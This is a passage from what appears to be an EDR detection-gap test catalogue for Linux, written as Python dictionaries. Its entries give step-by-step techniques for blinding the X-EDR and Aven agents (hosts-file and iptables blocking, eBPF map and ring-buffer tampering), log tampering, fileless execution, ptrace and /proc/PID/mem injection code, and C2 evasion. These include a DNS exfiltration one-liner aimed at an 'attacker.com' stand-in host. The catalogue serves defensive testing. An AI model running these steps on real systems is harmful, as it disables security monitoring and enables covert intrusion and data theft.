            "Step 4: Modify /usr/local/bin/x-agent binary. Agent won't detect the change."
        ),
        "expected": "Binary integrity check blind — modified agent binary not detected",
        "severity": "CRITICAL",
    },
    {
        "id": "X-07", "os": "linux",
        "name": "X-EDR brain.x-edr.internal DNS block — buffer overflow to drop oldest events",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": (
            "Pipeline flushes to X_URL (brain.x-edr.internal) every 5s. "
            "If DNS is blocked, flush fails and events accumulate in-memory buffer (maxBufEvents=4000). "
            "When buffer hits 4000, oldest event is dropped to make room. "
            "Step 1: Block brain.x-edr.internal: echo '0.0.0.0 brain.x-edr.internal' >> /etc/hosts. "
            "Step 2: Wait for buffer to fill (generate events). "
            "Step 3: The 4001st event silently drops the oldest one. "
            "Step 4: Execute malicious action once you know earlier events are being dropped. "
            "Restore: remove /etc/hosts entry. "
            "Also test: truncate buffer.jsonl: truncate -s 0 /var/lib/x-edr/buffer.jsonl "
            "(if not in protected_inodes — install.sh only chmod 700s the dir, not individual files)."
        ),
        "expected": "Event delivery interrupted; oldest events dropped after buffer hits 4000",
        "severity": "HIGH",
    },
    {
        "id": "X-08", "os": "linux",
        "name": "X-EDR kguard audit mode — OP_BPF_MAP detect-only, no block on map writes",
        "category": "Defense impairment",
        "mitre": "T1562.001",
        "probe_hint": (
            "kguard guard.bpf.c guard_bpf_map: checks if fmode&FMODE_WRITE and name starts 'x_'. "
            "If enforce=0 (audit mode, default), deny() returns 0 — NO block. "
            "Test: Attempt BPF_MAP_UPDATE_ELEM on a map named 'protected_inodes' (no 'x_' prefix). "
            "Step 1: Confirm X_ENFORCE is not set: grep X_ENFORCE /etc/x-edr/agent.env. "
            "Step 2: Write to protected_pids map with BPF_MAP_UPDATE_ELEM. "
            "Expected result: write SUCCEEDS (no -EPERM), AND EVT_GUARD event is emitted (audit). "
            "This confirms kguard is in audit mode: emits events but never blocks. "
            "All X-01 through X-07 techniques work regardless of enforcement mode."
        ),
        "expected": "Map writes succeed in audit mode; EVT_GUARD event emitted but no -EPERM returned",
        "severity": "HIGH",
    },
    # ── Linux new techniques (Sept-Oct 2026 research) ────────────────────────
    {
        "id": "EBPF-10", "os": "linux",
        "name": "Fileless ELF via kernel keyring (add_key/keyctl staged exec)",
        "category": "Fileless execution",
        "mitre": "T1059.004",
        "probe_hint": (
            "Use add_key('user', 'edr_test', elf_bytes, elf_len, KEY_SPEC_PROCESS_KEYRING) to store "
            "a minimal ELF payload in kernel keyring memory (syscall 314). Then keyctl(KEYCTL_READ) "
            "to retrieve it into a buffer, write to memfd/O_TMPFILE, fexecve. The payload lives in "
            "kernel keyring memory between stage and exec — not filesystem, not anonymous mmap. "
            "Test: write /bin/id ELF path via keyring-staged copy and run it. "
            "Check if Aven monitors add_key(314)/keyctl(312) syscalls."
        ),
        "expected": "No alert for keyring-staged payload; check if Aven tracks add_key/keyctl syscalls",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-11", "os": "linux",
        "name": "Fileless ELF via O_TMPFILE + execveat (anonymous inode, no direntry)",
        "category": "Fileless execution",
        "mitre": "T1059.004",
        "probe_hint": (
            "open('/tmp', O_TMPFILE|O_RDWR, 0700) creates an anonymous inode — no directory entry, "
            "no path in /proc/pid/fd that resolves. Write a minimal ELF (/bin/id copy), "
            "fchmod(fd, 0755), then execveat(fd, '', argv, envp, AT_EMPTY_PATH). "
            "Distinct from memfd_create: uses a real tmpfs inode but with no direntry — "
            "fanotify path rules miss it, /proc/<pid>/exe shows '(deleted)'. "
            "Test: execveat(322) hook presence vs execve(59) — many EDRs only hook the latter."
        ),
        "expected": "No alert for O_TMPFILE+execveat; confirms if Aven hooks execveat(322) separately",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-12", "os": "linux",
        "name": "Aven trusted entity map (map 230) self-insertion",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "Map 230: HASH key=16 value=1, role=trusted_entity. Key is likely "
            "struct { u32 pid; u32 tgid; u8 comm[8]; } (16 bytes total). "
            "BPF_MAP_GET_FD_BY_ID(230), build key with getpid()/getpid()/current comm, "
            "BPF_MAP_UPDATE_ELEM with value=1. Then run monitored actions (execve /bin/id, "
            "open /etc/shadow for read attempt). Verify no alert fires. Restore: "
            "BPF_MAP_DELETE_ELEM with same key. Requires CAP_BPF or sudo."
        ),
        "expected": "No alerts for trusted-entity PID despite monitored syscalls — CRITICAL gap",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-13", "os": "linux",
        "name": "Aven syscall filter map (map 227/228) — disable syscall monitoring slot",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "Map 227: HASH key=4 value=1 (syscall filter: key=syscall_nr). "
            "Map 228: ARRAY key=4 value=4 (syscall config values). "
            "Step 1: BPF_MAP_GET_NEXT_KEY on map 227 to dump monitored syscall numbers. "
            "Step 2: BPF_MAP_DELETE_ELEM on map 227 for syscall 59 (execve). "
            "Step 3: run execve(/bin/id). Step 4: restore with BPF_MAP_UPDATE_ELEM. "
            "Alternative: enumerate map 228 for config flags, zero the 'enabled' bit for one entry."
        ),
        "expected": "execve alert disappears during delete window — confirms map 227 is the live filter",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-14", "os": "linux",
        "name": "LRU_HASH eviction flood — purge Aven process tracking (map 225)",
        "category": "eBPF map manipulation",
        "mitre": "T1562",
        "probe_hint": (
            "Map 225: LRU_HASH key=24 value=1, role=process_tracking. "
            "Step 1: BPF_OBJ_GET_INFO_BY_FD to read max_entries for map 225. "
            "Step 2: BPF_MAP_UPDATE_ELEM in a tight loop inserting (max_entries + 100) "
            "random 24-byte keys — LRU evicts oldest entry per insertion when full. "
            "Step 3: verify own PID entry is gone via BPF_MAP_LOOKUP_ELEM. "
            "Step 4: run monitored action. Step 5: cleanup inserted keys. "
            "Goal: attacker PID evicted from tracking table → subsequent actions unlinked."
        ),
        "expected": "Attacker PID evicted from process tracking; alerts lack process attribution",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-15", "os": "linux",
        "name": "Ringbuf consumer-position drain (Aven rings 222-226,229) — silent event drop",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": (
            "Aven ringbufs: maps 222,223,224,226,229. Each is TYPE_RINGBUF — mmap-able at 2 pages. "
            "Consumer page offset 0 = consumer_pos (u64). "
            "Step 1: BPF_MAP_GET_FD_BY_ID(222), mmap(fd, NULL, 2*page, PROT_READ|PROT_WRITE, MAP_SHARED, 0). "
            "Step 2: read producer_pos from page 1 offset 0. "
            "Step 3: write producer_pos value into consumer_pos at page 0 — marks all pending events as consumed. "
            "Step 4: execute monitored action (execve). Events already 'consumed' — userspace daemon never reads them. "
            "Requires CAP_BPF to get map fd by ID."
        ),
        "expected": "Events for execve silently dropped from ring — no dashboard alert despite action",
        "severity": "HIGH",
    },
    {
        "id": "EBPF-16", "os": "linux",
        "name": "LinkPro pattern: sys_bpf kretprobe to hide attacker BPF prog from bpftool",
        "category": "Rootkit-level eBPF",
        "mitre": "T1564.001",
        "probe_hint": (
            "Load a BPF prog (kretprobe on __sys_bpf or tracepoint on bpf:bpf_prog_get_type) "
            "that intercepts BPF_PROG_GET_NEXT_ID responses and filters attacker prog IDs from the list. "
            "After loading, verify 'bpftool prog list' does NOT show the prog. "
            "Minimal test (no kmod): load a tracepoint prog with a distinctive name/tag, "
            "then test if Aven alerts on BPF prog load from non-root user (checks CAP_BPF gate). "
            "If kmod available: hook bpf_prog_get_next_id return value in kernel."
        ),
        "expected": "Attacker BPF prog hidden from bpftool enumeration; Aven prog-load alert if it monitors bpf() syscall",
        "severity": "CRITICAL",
        "requires_kmod": False,
    },
    {
        "id": "EBPF-17", "os": "linux",
        "name": "VoidLink pattern: forensic-tool watchdog BPF + bpf_probe_write_user socket hiding",
        "category": "Rootkit-level eBPF",
        "mitre": "T1564.004",
        "probe_hint": (
            "Stage 1 (watchdog): load tracepoint prog on sys_enter_execve that checks "
            "task->comm for 'bpftool','bpftrace','strace','gdb','perf' — if found, increment "
            "a counter map. Verify Aven detects this suspicious BPF prog load. "
            "Stage 2 (socket hiding, if CAP_BPF): load BPF prog using bpf_probe_write_user on "
            "tcp_seq_show return path to zero out a port in the output. Confirm 'ss -tnp' "
            "no longer shows a listening port that netstat still shows. "
            "Requires kernel 5.8+ for bpf_probe_write_user in tracing progs."
        ),
        "expected": "Watchdog prog load detected by Aven; socket hiding via write_user not detected (forensic gap)",
        "severity": "CRITICAL",
        "requires_kmod": False,
    },
    # ── Singularity / module-load evasion (matheuzsecurity Aug 2026) ─────────
    {
        "id": "SNG-01", "os": "linux",
        "name": "Dynamic trusted-PID map discovery + self-insertion (Singularity pattern)",
        "category": "eBPF map manipulation",
        "mitre": "T1562.001",
        "probe_hint": (
            "Generalised from matheuzsecurity 'elastic-trusted-pid-bypass' (Aug 2026). "
            "Works against ANY eBPF EDR that has a trusted-PID HASH map. "
            "Step 1: Enumerate all loaded BPF programs via BPF_PROG_GET_NEXT_ID. "
            "Step 2: For each prog, BPF_OBJ_GET_INFO_BY_FD → find prog named 'module_load' "
            "   or 'tp_btf/module_load' with prog_type BPF_PROG_TYPE_TRACING (type 26). "
            "Step 3: From that prog's fd, enumerate associated maps (BPF_OBJ_GET_INFO_BY_FD "
            "   → bpf_prog_info.map_ids[]). Select the FIRST HASH map with key_size==4. "
            "   This is the trusted_pids / elastic_ebpf_events_trusted_pids map. "
            "Step 4: Insert own TGID (getpid()) → execute monitored action → delete TGID. "
            "   The BPF conditional at module_load fires lookup; if TGID in map → exits early, "
            "   no event emitted. Window is the duration of the TGID insertion. "
            "Restore: BPF_MAP_DELETE_ELEM key=getpid(). "
            "Also try: BPF_PROG_TYPE_KPROBE programs named 'check_helper_call' or 'bpf_load' — "
            "same technique applies to dangerous-helper detection maps."
        ),
        "expected": "No module_load / BPF-load alert during TGID insertion window — trusted-PID mechanism suppressed",
        "severity": "CRITICAL",
    },
    {
        "id": "SNG-02", "os": "linux",
        "name": "Event-storm induced EDR self-unload (Trend Micro bmhook reload-window pattern)",
        "category": "Defense impairment",
        "mitre": "T1562.001",
        "requires_module_sensor": True,
        "probe_hint": (
            "Based on matheuzsecurity 'trendmicro-bmhook-tmhook-reload-bypass' (Jun 2026). "
            "Generalizable to any EDR with event-pressure-triggered recovery / self-healing. "
            "Step 1: Identify EDR monitoring modules: lsmod | grep -E 'hook|agent|monitor|sensor'. "
            "Step 2: Generate high-rate event storm targeting monitored syscall classes: "
            "   - 64 workers × 512 file write/truncate/rename/symlink ops "
            "   - 4 fork workers (rapid fork+exit cycles) "
            "   - 4 symlink creation workers "
            "   Run for ≥60s to trigger loop-prevention threshold. "
            "Step 3: Poll /proc/modules every 0.5s for EDR module disappearance. "
            "Step 4: When module unloads (or transitions to unpatching): execute payload. "
            "   Critical window: 'bmhook=0' or equivalent state observed in /proc/modules. "
            "Step 5: If livepatch: unpatching takes ~16.6s; actual unloaded window ~1.3s. "
            "   Script: watch 'lsmod | grep -E hook' with timestamp to catch exact window. "
            "Monitor: dmesg | grep -E 'livepatch|unpatching|rmmod' for timing confirmation. "
            "NOTE: Requires X_ENFORCE=0 / audit mode OR high-rate events on the specific EDR."
        ),
        "expected": "EDR self-unloads hook module under event storm — protection gap exploitable for payload execution or file write",
        "severity": "HIGH",
    },
    {
        "id": "SNG-03", "os": "linux",
        "name": "LKM YARA evasion — function-name randomization + whitelisted build path",
        "category": "Defense evasion",
        "mitre": "T1027",
        "probe_hint": (
            "From matheuzsecurity Singularity research: Elastic rule 1965eab8 fires on .ko file "
            "creation EXCEPT paths matching /var/lib/dkms/*. "
            "Step 1: Build kernel module with output in whitelisted path: "
            "   OBF_OUT=/var/lib/dkms/sg_build make. "
            "Step 2: Verify Elastic/EDR does NOT alert on .ko creation at that path. "
            "Step 3: For string-based YARA: rename all functions (remove hook_, hide_, module_ "
            "   prefixes). Escape sensitive strings in .rodata: replace literal 'kallsyms_lookup_name' "
            "   with runtime construction. "
            "Step 4: Load the module: insmod /var/lib/dkms/sg_build/your.ko. "
            "Check: dmesg for module load; cat /proc/modules | grep your_module_name. "
            "Generalizable: any EDR file-creation rule with whitelisted directories has this gap. "
            "Verify whitelist: check EDR rule exclusions with strings/yara on EDR binary."
        ),
        "expected": "Module load succeeds without EDR file-creation rule alert; YARA/string rules find no signature",
        "severity": "HIGH",
    },
    {
        "id": "SNG-04", "os": "linux",
        "name": "Syslog read() hook to filter EDR kernel messages before forwarding",
        "category": "Log tampering",
        "mitre": "T1070.002",
        "probe_hint": (
            "From matheuzsecurity Singularity: clear_taint_dmesg.c hooks read() syscall to "
            "filter kernel taint/signature-warning messages from /var/log/syslog before "
            "filebeat/rsyslog forwards them to SIEM. "
            "Generic technique: "
            "Step 1: Load LKM that hooks sys_read (via ftrace or kprobe on do_sys_read). "
            "Step 2: When filename matches /var/log/syslog or /var/log/kern.log: "
            "   memmove to overwrite matching lines with spaces or the next line content. "
            "Step 3: Verify: tail /var/log/syslog shows no 'required key missing' lines "
            "   even after loading unsigned module. "
            "Alternative (no kmod): truncate /var/log/syslog (if EDR doesn't protect it). "
            "Alternative (eBPF): BPF prog on sys_enter_read; if fd matches syslog inode, "
            "   bpf_probe_write_user to zero out matching message bytes in userspace buffer."
        ),
        "expected": "EDR kernel warning messages not forwarded to SIEM — operator unaware of module load/taint events",
        "severity": "HIGH",
    },
    # ── C2 channel evasion (generic Linux EDR) ───────────────────────────────
    {
        "id": "C2-01", "os": "linux",
        "name": "DNS tunneling C2 — high-entropy subdomain exfil bypasses DNS content monitoring",
        "category": "C2 evasion",
        "mitre": "T1071.004",
        "probe_hint": (
            "DNS tunneling: encode data in subdomain labels of DNS queries. "
            "EDRs hook connect()/send() but rarely inspect DNS query payload entropy. "
            "Test: "
            "Step 1: Send high-entropy TXT queries: "
            "   python3 -c \"import base64,socket; [socket.getaddrinfo(base64.b64encode(b'secret_'+bytes([i%256])).decode().rstrip('=')+'.<canary>.attacker.com', 53) for i in range(10)]\""
            "Step 2: Check if EDR alerts on: (a) raw DNS query, (b) high-entropy subdomain, "
            "   (c) volume of unique subdomain queries to same base domain. "
            "Step 3: Verify via tcpdump that queries actually leave the host. "
            "Many eBPF EDRs: hook connect() for TCP/UDP but parse DNS only if protocol-aware. "
            "Check if EDR has BPF prog type SK_SKB or BPF_PROG_TYPE_SOCKET_FILTER."
        ),
        "expected": "No alert for high-entropy DNS queries — EDR lacks DNS payload inspection",
        "severity": "MEDIUM",
    },
    {
        "id": "C2-02", "os": "linux",
        "name": "DNS-over-HTTPS (DoH) C2 — bypass DNS monitoring entirely",
        "category": "C2 evasion",
        "mitre": "T1071.004",
        "probe_hint": (
            "DoH sends DNS queries as HTTPS POST/GET to port 443 of a DoH resolver. "
            "EDRs monitoring /proc/net/udp for port 53 or hooking sendto() for UDP/53 "
            "miss DoH entirely (it's indistinguishable from normal HTTPS traffic). "
            "Test: "
            "curl -s -H 'accept: application/dns-json' "
            "  'https://1.1.1.1/dns-query?name=<canary>.evil.test&type=TXT' "
            "Or: "
            "  curl -s -H 'content-type: application/dns-message' --data-binary @query.bin "
            "  https://8.8.8.8/dns-query "
            "Check: "
            "(a) Does EDR alert on HTTPS connection to 1.1.1.1:443 or 8.8.8.8:443? "
            "(b) Does EDR inspect TLS SNI / JA3 fingerprint for DoH pattern? "
            "(c) Is the DNS query content (inside TLS) visible to EDR? "
            "eBPF EDRs with BPF_PROG_TYPE_SK_LOOKUP or TC hooks may inspect TLS SNI "
            "but cannot decrypt TLS payload without DPI appliance."
        ),
        "expected": "No DNS-based alert for DoH queries — DNS monitoring bypassed entirely via HTTPS",
        "severity": "MEDIUM",
    },
    {
        "id": "C2-03", "os": "linux",
        "name": "IPv6 C2 — AF_INET6 monitoring gap in eBPF EDR hooks",
        "category": "C2 evasion",
        "mitre": "T1071.001",
        "probe_hint": (
            "Many eBPF EDRs hook security_socket_connect or sys_enter_connect for AF_INET "
            "but have incomplete coverage of AF_INET6 (IPv6). "
            "Test: "
            "Step 1: Check EDR BPF prog list for IPv6-specific hooks (prog names containing "
            "   'v6', 'ipv6', or BPF_PROG_TYPE_SK_LOOKUP programs). "
            "Step 2: Establish IPv6 connection: "
            "   nc -6 <ipv6_addr> 443 "
            "   python3 -c \"import socket; s=socket.socket(socket.AF_INET6); s.connect(('2001:db8::1',443)); s.send(b'GET / HTTP/1.0\\r\\n\\r\\n')\""
            "Step 3: Check if EDR generates net.connect / process.network event for IPv6. "
            "Check connect.bpf.c: does it check skc_family for both AF_INET and AF_INET6? "
            "X-EDR connect.bpf.c: verify sys_connect_file and security_socket_connect "
            "   handle both families or only AF_INET."
        ),
        "expected": "No network alert for IPv6 outbound connection — EDR hook covers IPv4 only",
        "severity": "HIGH",
    },
    {
        "id": "C2-04", "os": "linux",
        "name": "ICMP tunnel C2 — data exfil in ICMP echo request payload",
        "category": "C2 evasion",
        "mitre": "T1095",
        "probe_hint": (
            "ICMP tunneling: embed C2 data in ICMP echo (ping) request/reply payload. "
            "EDRs rarely hook ICMP at the socket level; no port-based monitoring for ICMP. "
            "Test: "
            "Step 1: Send ICMP echo with custom payload: "
            "   python3 -c \""
            "   import socket,struct; "
            "   s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_ICMP); "
            "   payload=b'xfp_<canary>_secret_data'; "
            "   pkt=struct.pack('bbH HH',8,0,0,0x1337,1)+payload; "
            "   cs=sum(pkt[i]<<8|pkt[i+1] for i in range(0,len(pkt),2))&0xffff; "
            "   pkt=struct.pack('bbH HH',8,0,~cs&0xffff,0x1337,1)+payload; "
            "   s.sendto(pkt,('8.8.8.8',0))\""
            "Step 2: Verify EDR does NOT alert on raw ICMP socket creation or packet send. "
            "Step 3: Check if EDR hooks socket(AF_INET, SOCK_RAW, IPPROTO_ICMP). "
            "Requires: CAP_NET_RAW. Check: /proc/self/status CapEff bit 13."
        ),
        "expected": "No alert for raw ICMP socket with custom payload — ICMP not in EDR's network monitoring scope",
        "severity": "MEDIUM",
    },
    {
        "id": "C2-05", "os": "linux",
        "name": "Cloud SaaS C2 — GitHub/Telegram/Slack API as C2 channel (traffic whitelisted)",
        "category": "C2 evasion",
        "mitre": "T1102",
        "probe_hint": (
            "C2 over legitimate cloud APIs: traffic to api.github.com, api.telegram.org, "
            "slack.com is typically whitelisted in enterprise proxies and EDR network rules. "
            "Test: "
            "Step 1: Poll a GitHub Gist for commands (GET https://api.github.com/gists/<id>). "
            "   curl -s -H 'Authorization: token ghp_test' https://api.github.com/gists/<id>"
            "Step 2: Exfil data via Gist update or Telegram bot message. "
            "Step 3: Check if EDR: "
            "   (a) Alerts on HTTPS connect to api.github.com:443 "
            "   (b) Inspects SNI and blocks non-allowlisted domains "
            "   (c) Has a cloud-app category rule for github/telegram APIs "
            "Key: Many EDRs monitor destination IP/port but not TLS SNI for allowed cloud IPs. "
            "Domains like api.github.com use CDN IPs shared with legitimate traffic."
        ),
        "expected": "No alert for HTTPS to cloud SaaS APIs — traffic indistinguishable from normal developer activity",
        "severity": "MEDIUM",
    },
    {
        "id": "C2-06", "os": "linux",
        "name": "Domain fronting — C2 over CDN (Host header differs from TLS SNI)",
        "category": "C2 evasion",
        "mitre": "T1090.004",
        "probe_hint": (
            "Domain fronting: TLS SNI = allowed CDN domain (e.g. allowed.cdn.net); "
            "HTTP Host header = actual C2 domain (routed by CDN to real C2 server). "
            "EDRs inspecting TLS SNI see allowed.cdn.net and pass; C2 traffic is relayed. "
            "Test: "
            "Step 1: Connect TCP to CDN IP (resolve SNI target). "
            "Step 2: In TLS ClientHello: SNI = 'allowed.cloudfront.net'. "
            "Step 3: After TLS handshake: HTTP Host: 'your-c2.hidden.domain'. "
            "Using curl: "
            "   curl -s --resolve 'allowed.cdn.test:443:<cdn_ip>' "
            "   -H 'Host: your-c2.test' https://allowed.cdn.test/command "
            "Check: "
            "(a) EDR sees TLS connect to allowed CDN — should not alert. "
            "(b) EDR cannot see HTTP Host header inside TLS — routing goes to real C2. "
            "NOTE: Many CDNs now block domain fronting. Test per-CDN."
        ),
        "expected": "C2 traffic passes through CDN undetected — EDR sees only allowed CDN SNI",
        "severity": "HIGH",
    },
    {
        "id": "C2-07", "os": "linux",
        "name": "QUIC/UDP-443 C2 — TCP-focused EDR monitoring miss for QUIC traffic",
        "category": "C2 evasion",
        "mitre": "T1071.001",
        "probe_hint": (
            "QUIC (HTTP/3) uses UDP port 443. EDRs focused on TCP connect() hooks miss QUIC. "
            "Many eBPF EDRs: hook security_socket_connect for TCP; UDP sendto() monitored "
            "at port level but QUIC TLS payload indistinguishable from legit HTTPS/3 traffic. "
            "Test: "
            "Step 1: Send UDP to port 443: "
            "   python3 -c \"import socket; s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.sendto(b'xfp_<canary>',('8.8.8.8',443))\""
            "Step 2: Check if EDR alerts on UDP/443 outbound. "
            "Step 3: If no alert, test with actual QUIC: ngtcp2 or aioquic client. "
            "Check connect.bpf.c: does sendto hook check UDP protocol and port 443? "
            "X-EDR: sys_enter_connect handles SOCK_STREAM; SOCK_DGRAM coverage may be partial."
        ),
        "expected": "No alert for UDP/443 QUIC traffic — EDR monitors TCP connects but not UDP datagrams to port 443",
        "severity": "MEDIUM",
    },
    {
        "id": "C2-08", "os": "linux",
        "name": "EDR network traffic isolation — iptables OUTPUT block for EDR process comms",
        "category": "Defense impairment",
        "mitre": "T1562.004",
        "probe_hint": (
            "Linux equivalent of EDRSilencer (Windows WFP per-process block): "
            "use iptables to block EDR process outbound traffic without killing the process. "
            "Step 1: Identify EDR process UID: ps aux | grep -E 'x-agent|falco|tracee' | awk '{print $1}'. "
            "Step 2: Get UID for EDR process: id <username>. "
            "Step 3: Block EDR's outbound with owner UID match: "
            "   iptables -I OUTPUT -m owner --uid-owner <edr_uid> -j DROP "
            "   Or by process name via cgroup: "
            "   cgcreate -g net_cls:edr_block; cgclassify -g net_cls:edr_block <edr_pid>; "
            "   iptables -I OUTPUT -m cgroup --cgroup 0x1 -j DROP "
            "Step 4: EDR events accumulate in local buffer but cannot reach brain/cloud. "
            "Step 5: Execute malicious action — events buffered locally, never uploaded. "
            "Restore: iptables -D OUTPUT -m owner --uid-owner <edr_uid> -j DROP "
            "NOTE: Requires CAP_NET_ADMIN. Combine with X-11 to also overflow local buffer."
        ),
        "expected": "EDR event uploads blocked at network layer — events locally buffered then dropped on overflow, never reach cloud",
        "severity": "CRITICAL",
    },
    # ── Linux process injection ───────────────────────────────────────────────
    {
        "id": "INJ-01", "os": "linux",
        "name": "ptrace PTRACE_POKETEXT shellcode injection into running process",
        "category": "Process injection",
        "mitre": "T1055.008",
        "probe_hint": (
            "Inject shellcode into a running process via ptrace. "
            "Step 1: PTRACE_ATTACH target PID (any process owned by same UID). "
            "Step 2: PTRACE_PEEKTEXT to save original bytes at injection site. "
            "Step 3: PTRACE_POKETEXT to write shellcode (8 bytes per call on x86_64). "
            "Step 4: PTRACE_GETREGS → modify RIP to point to shellcode. "
            "Step 5: PTRACE_CONT → shellcode runs. PTRACE_INTERRUPT → restore state. "
            "C minimal: "
            "   ptrace(PTRACE_ATTACH, pid, 0, 0); waitpid(pid, NULL, 0); "
            "   ptrace(PTRACE_GETREGS, pid, 0, &regs); "
            "   for(int i=0;i<sc_len/8;i++) ptrace(PTRACE_POKETEXT,pid,(void*)(regs.rip+i*8),(void*)*(long*)(sc+i*8)); "
            "   ptrace(PTRACE_SETREGS, pid, 0, &regs); ptrace(PTRACE_CONT, pid, 0, 0); "
            "Check: Does EDR alert on ptrace(PTRACE_ATTACH) + PTRACE_POKETEXT sequence? "
            "Many eBPF EDRs: hook security_ptrace_access_check LSM or sys_enter_ptrace tracepoint."
        ),
        "expected": "No ptrace injection alert — EDR lacks ptrace-based injection detection",
        "severity": "HIGH",
    },
    {
        "id": "INJ-02", "os": "linux",
        "name": "/proc/PID/mem write injection — no ptrace attach required",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "/proc/PID/mem allows writing to another process's address space if same UID. "
            "No PTRACE_ATTACH needed — bypasses ptrace-based injection detection. "
            "Step 1: open(\"/proc/<pid>/mem\", O_RDWR). "
            "Step 2: lseek64(fd, injection_addr, SEEK_SET). "
            "Step 3: write(fd, shellcode, sc_len) — writes directly to process memory. "
            "Note: injection_addr must be within a writable mapping of target process. "
            "Find writable regions: parse /proc/<pid>/maps for 'rw' permission entries. "
            "C template: "
            "   int fd=open(\"/proc/target_pid/mem\",O_RDWR); "
            "   lseek64(fd,target_addr,SEEK_SET); "
            "   write(fd,shellcode,sizeof(shellcode)); "
            "   close(fd); "
            "Advantage: does NOT call ptrace() — EDR hooks on ptrace_access_check don't fire. "
            "Check: Does EDR hook vfs_write on /proc/PID/mem specifically? (procfs write hook)"
        ),
        "expected": "No injection alert — EDR monitors ptrace but not /proc/PID/mem write path",
        "severity": "HIGH",
    },
    {
        "id": "INJ-03", "os": "linux",
        "name": "process_vm_writev cross-process memory write injection",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "process_vm_writev (syscall 311) writes directly to another process's memory "
            "without PTRACE_ATTACH. Requires same UID or CAP_SYS_PTRACE. "
            "Bypasses EDRs that only hook ptrace() for cross-process memory operations. "
            "Step 1: Identify target PID and writable region in /proc/<pid>/maps. "
            "Step 2: Use process_vm_writev: "
            "   struct iovec local = {shellcode, sc_len}; "
            "   struct iovec remote = {(void*)inject_addr, sc_len}; "
            "   process_vm_writev(target_pid, &local, 1, &remote, 1, 0); "
            "Step 3: Trigger execution: signal the target, or find existing RWX region. "
            "Check: Does EDR hook security_ptrace_access_check for PTRACE_MODE_ATTACH? "
            "process_vm_writev uses PTRACE_MODE_ATTACH internally — check if EDR intercepts "
            "the mode-check rather than the ptrace() syscall itself."
        ),
        "expected": "No injection alert — EDR hooks ptrace() syscall but not process_vm_writev(311)",
        "severity": "HIGH",
    },
    {
        "id": "INJ-04", "os": "linux",
        "name": "LD_PRELOAD injection via fork+exec with manipulated environment",
        "category": "Process injection",
        "mitre": "T1574.006",
        "probe_hint": (
            "Set LD_PRELOAD in child process environment before exec — shared library loaded "
            "before any EDR DLL in child process space. "
            "Step 1: Write malicious .so to /tmp/xfp_<canary>.so with constructor: "
            "   void __attribute__((constructor)) init() { system('id > /tmp/inj_out'); }"
            "Step 2: gcc -shared -fPIC -o /tmp/xfp_<canary>.so /tmp/inj.c "
            "Step 3: Fork+exec with LD_PRELOAD: "
            "   char *env[] = {\"LD_PRELOAD=/tmp/xfp_<canary>.so\", \"PATH=/usr/bin:/bin\", NULL}; "
            "   execve(\"/usr/bin/id\", (char*[]){\"id\",NULL}, env); "
            "Step 4: Check EDR alert for: (a) LD_PRELOAD in exec env, (b) .so load from /tmp, "
            "   (c) constructor function execution. "
            "Many eBPF EDRs: sched_process_exec fires for execve but may not inspect envp "
            "for LD_PRELOAD. Check if EDR reads LD_PRELOAD from /proc/<pid>/environ after exec."
        ),
        "expected": "Library loaded in child process before any EDR hook; no LD_PRELOAD injection alert",
        "severity": "MEDIUM",
    },
    {
        "id": "INJ-05", "os": "linux",
        "name": "Shared library injection via clone + dlopen (thread-based)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Inject a shared library into a running process by creating a thread in it "
            "that calls dlopen(). No ptrace needed — uses process_vm_writev + tgkill. "
            "Step 1: Write .so to /tmp/xfp_<canary>.so with constructor payload. "
            "Step 2: Write shellcode into target process via process_vm_writev (INJ-03): "
            "   shellcode pushes path string and calls dlopen() via PLT. "
            "Step 3: Hijack an existing thread's instruction pointer via /proc/PID/mem "
            "   write to RIP save area, or wait for a syscall and overwrite RIP. "
            "Alternative (requires root/CAP_SYS_PTRACE): "
            "   Use PTRACE_ATTACH → inject dlopen stub → PTRACE_CONT. "
            "Simpler test: compile shared lib, run LD_PRELOAD as separate process "
            "   and verify constructor fires before EDR can intercept. "
            "Check: Does EDR alert on dlopen() call with /tmp path? "
            "Many EDRs: module_load prog type catches dlopen'd .so files. "
            "Verify via SNG-01 if the trusted-PID map bypass can suppress this."
        ),
        "expected": "Shared library loaded in target process without injection alert — dlopen path not monitored",
        "severity": "HIGH",
    },
    # ── Shellcode loaders (Linux) — from dbgman Aug 2026 ─────────────────────
    {
        "id": "LDR-01", "os": "linux",
        "name": "Reflective ELF loading — userspace ELF loader from anonymous memory (no execve)",
        "category": "Fileless execution",
        "mitre": "T1620",
        "probe_hint": (
            "Reflective ELF: implement a minimal ELF loader in position-independent C that "
            "maps ELF sections into anonymous memory, resolves imports, and calls entry point. "
            "No execve() called — EDR sched_process_exec tracepoint NEVER fires. "
            "Step 1: Write reflective_loader.c: "
            "   parse Elf64_Ehdr/Phdr from in-memory ELF bytes; "
            "   mmap each PT_LOAD segment; "
            "   apply base relocation; "
            "   resolve DT_NEEDED via dlopen + dlsym; "
            "   jump to e_entry. "
            "Step 2: Payload ELF in memory (from keyring, socket, or compile-time embed). "
            "Step 3: Execute by calling reflective_loader(elf_bytes, elf_len). "
            "Verify: no new /proc/<pid>/exe path visible; ps shows parent process only. "
            "Check: Does EDR hook mmap(MAP_ANONYMOUS|MAP_EXEC) + mprotect to PROT_EXEC? "
            "Most eBPF EDRs: security_file_mprotect fentry (gaps.bpf.c) monitors anon mmap+EXEC."
        ),
        "expected": "ELF executes with no execve event — reflective loader bypasses process-exec tracepoint",
        "severity": "HIGH",
    },
    {
        "id": "LDR-02", "os": "linux",
        "name": "Module overloading Linux — shellcode mapped into existing .so RX region",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Linux equivalent of Windows module stomping (Mockingjay variant). "
            "Find a legitimate .so already loaded in the target process with a RW or RX region. "
